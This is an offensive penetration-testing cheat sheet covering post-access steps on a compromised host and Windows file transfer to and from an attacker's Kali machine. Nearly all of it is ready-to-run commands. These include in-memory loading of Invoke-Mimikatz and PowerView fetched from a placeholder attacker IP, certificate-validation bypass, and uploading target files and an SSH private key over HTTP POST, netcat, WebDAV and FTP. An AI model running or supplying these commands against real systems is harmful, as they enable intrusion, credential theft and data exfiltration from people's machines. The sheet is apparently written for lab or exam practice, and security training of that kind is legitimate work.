# Post-Initial Access Checklist (Before File Transfer)

## 1. Stabilize Your Shell (Do Not Lose Access)
* **How to Use:** Basic reverse shells break easily if you press `Ctrl+C` or run interactive tools. Upgrade it first.

**Linux (Spawn Full TTY):**
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## 2. Check Who & Where You Are (Situational Awareness)
* **How to Use:** Find out your current user privileges, machine name, and current directory.

**Linux:**
```bash
whoami && id && hostname && pwd
```

**Windows:**
```cmd
whoami /all & hostname & cd
```

---

## 3. Check OS & Architecture (32-bit vs 64-bit)
* **How to Use:** Check the exact OS version and architecture so you upload the matching binary (`x64` vs `x86`).

**Linux:**
```bash
uname -a && cat /etc/os-release
```

**Windows:**
```cmd
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
```

---

## 4. Find a Writable Folder (Where to Save Tools)
* **How to Use:** Most system folders block file creation. Move into a public temp folder before downloading anything.

**Linux (Move to `/tmp` or `/dev/shm`):**
```bash
cd /tmp
```

**Windows (Move to `Public` or `Temp`):**
```cmd
cd C:\Users\Public
```

---

## 5. Check Available Transfer Tools on Target
* **How to Use:** Check which built-in tools exist on the target to choose the easiest transfer method.

**Linux:**
```bash
which wget curl python3 nc scp base64
```

**Windows:**
```cmd
where powershell certutil curl bitsadmin ftp
```

---

## 6. Test Outbound Connection to Your Kali Machine
* **How to Use:** Start a listener (`python3 -m http.server 80`) or `tcpdump` on Kali, then test if the target can reach your IP. If blocked, use **Base64 Copy-Paste**.

**Linux (Test HTTP Reachability):**
```bash
curl -I http://<ATTACK_IP>
```

**Windows (Test HTTP Reachability):**
```powershell
iwr http://<ATTACK_IP> -UseBasicParsing
```





# 🔄 Windows File Transfer Commands

## 1. Download (Kali to Windows)

### A. SMB (Port 445)
* **How to Use:** Start the SMB server on Kali inside the folder where your file is saved, then run `copy` on Windows `cmd.exe`.

**Kali (Start SMB Server):**
```bash
sudo impacket-smbserver share -smb2support /tmp/smbshare
```

**Windows (`cmd.exe` — Copy File):**
```cmd
copy \\<ATTACK_IP>\share\nc.exe
```

**With Credentials (If Guest Access Blocked):**
* **How to Use:** Start SMB with `-user` and `-password` on Kali, mount it as drive `n:` on Windows, then copy.

**Kali (Start Authenticated SMB Server):**
```bash
sudo impacket-smbserver share -smb2support /tmp/smbshare -user test -password test
```

**Windows (`cmd.exe` — Mount Drive & Copy):**
```cmd
net use n: \\<ATTACK_IP>\share /user:test test
copy n:\nc.exe
```

---

### B. PowerShell Web Download (HTTP/HTTPS)
* **How to Use:** Start a Python web server on Kali where your file is saved, then run one of the PowerShell commands on Windows.

**Kali (Start HTTP Server):**
```bash
python3 -m http.server 80
```

**Windows (Save to Disk — `Net.WebClient`):**
```powershell
(New-Object Net.WebClient).DownloadFile('http://<ATTACK_IP>/PowerView.ps1', 'C:\Users\Public\PowerView.ps1')
```

**Windows (Save to Disk — `Invoke-WebRequest`):**
```powershell
iwr http://<ATTACK_IP>/PowerView.ps1 -OutFile C:\Users\Public\PowerView.ps1
```

**Windows (Fileless in RAM — Bypasses Disk AV):**
```powershell
IEX (New-Object Net.WebClient).DownloadString('http://<ATTACK_IP>/Invoke-Mimikatz.ps1')
```

**Windows (Bypass IE First-Launch Error):**
```powershell
iwr http://<ATTACK_IP>/PowerView.ps1 -UseBasicParsing -OutFile C:\Users\Public\PowerView.ps1
```

**Windows (Bypass Untrusted SSL Certificate):**
```powershell
[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}
```

---

### C. Base64 (No Network)
* **How to Use:** Encode the file into a single-line string on Kali, paste it into Windows PowerShell to decode, then verify the MD5 hash matches.

**Kali (Check MD5 Hash & Encode to Base64):**
```bash
md5sum id_rsa
cat id_rsa | base64 -w 0; echo
```

**Windows (Decode Base64 & Verify MD5 Hash):**
```powershell
[IO.File]::WriteAllBytes("C:\Users\Public\id_rsa", [Convert]::FromBase64String("<BASE64_STRING>"))
Get-FileHash C:\Users\Public\id_rsa -Algorithm md5
```

---

### D. FTP Download (Port 21)
* **How to Use:** Start `pyftpdlib` on Kali, then download via PowerShell or feed `ftpcommand.txt` to `ftp.exe` in a non-interactive shell.

**Kali (Start FTP Server):**
```bash
sudo python3 -m pyftpdlib --port 21
```

**Windows (PowerShell Download):**
```powershell
(New-Object Net.WebClient).DownloadFile('ftp://<ATTACK_IP>/file.txt', 'C:\Users\Public\ftp-file.txt')
```

**Windows (`cmd.exe` — Non-Interactive Shell):**
```cmd
echo open <ATTACK_IP> > ftpcommand.txt
echo USER anonymous >> ftpcommand.txt
echo binary >> ftpcommand.txt
echo GET file.txt >> ftpcommand.txt
echo bye >> ftpcommand.txt
ftp -v -n -s:ftpcommand.txt
```

---

## 2. Upload (Windows to Kali)

### A. Base64
* **How to Use:** Convert the target file to a Base64 string on Windows PowerShell, copy the output, and decode it back to a file on Kali.

**Windows (Encode File to Base64):**
```powershell
[Convert]::ToBase64String((Get-Content -path "C:\Windows\System32\drivers\etc\hosts" -Encoding byte))
```

**Kali (Decode Base64 Back to File):**
```bash
echo "<BASE64_STRING>" | base64 -d > hosts
```

---

### B. PowerShell Web Upload (`uploadserver` / Netcat)
* **How to Use:** Run `uploadserver` on Kali and upload using `PSUpload.ps1`, OR listen with Netcat (`nc`) and send the Base64 file via HTTP `POST`.

**Kali (Start Python Upload Server):**
```bash
python3 -m uploadserver
```

**Windows (Upload via `PSUpload.ps1`):**
```powershell
IEX(New-Object Net.WebClient).DownloadString('http://<ATTACK_IP>/PSUpload.ps1')
Invoke-FileUpload -Uri http://<ATTACK_IP>:8000/upload -File C:\Windows\System32\drivers\etc\hosts
```

**Kali (Alternative — Netcat Listener):**
```bash
nc -lvnp 8000
```

**Windows (Alternative — POST Base64 to Netcat):**
```powershell
$b64 = [System.convert]::ToBase64String((Get-Content -Path 'C:\Windows\System32\drivers\etc\hosts' -Encoding Byte))
Invoke-WebRequest -Uri http://<ATTACK_IP>:8000/ -Method POST -Body $b64
```

---

### C. WebDAV (SMB Over HTTP — Port 80)
* **How to Use:** Start `wsgidav` on Kali (Port 80), then copy the Windows file to `\DavWWWRoot\` to bypass SMB (Port 445) firewall blocks.

**Kali (Start WebDAV Server):**
```bash
sudo wsgidav --host=0.0.0.0 --port=80 --root=/tmp --auth=anonymous
```

**Windows (`cmd.exe` — Copy File Over WebDAV):**
```cmd
copy C:\Users\Public\SourceCode.zip \\<ATTACK_IP>\DavWWWRoot\
```

---

### D. FTP Upload (Port 21)
* **How to Use:** Start `pyftpdlib` with `--write` on Kali, then upload from Windows using PowerShell or `ftpcommand.txt`.

**Kali (Start Writable FTP Server):**
```bash
sudo python3 -m pyftpdlib --port 21 --write
```

**Windows (PowerShell Upload):**
```powershell
(New-Object Net.WebClient).UploadFile('ftp://<ATTACK_IP>/ftp-hosts', 'C:\Windows\System32\drivers\etc\hosts')
```

**Windows (`cmd.exe` — Non-Interactive Shell):**
```cmd
echo open <ATTACK_IP> > ftpcommand.txt
echo USER anonymous >> ftpcommand.txt
echo binary >> ftpcommand.txt
echo PUT c:\windows\system32\drivers\etc\hosts >> ftpcommand.txt
echo bye >> ftpcommand.txt
ftp -v -n -s:ftpcommand.txt
```
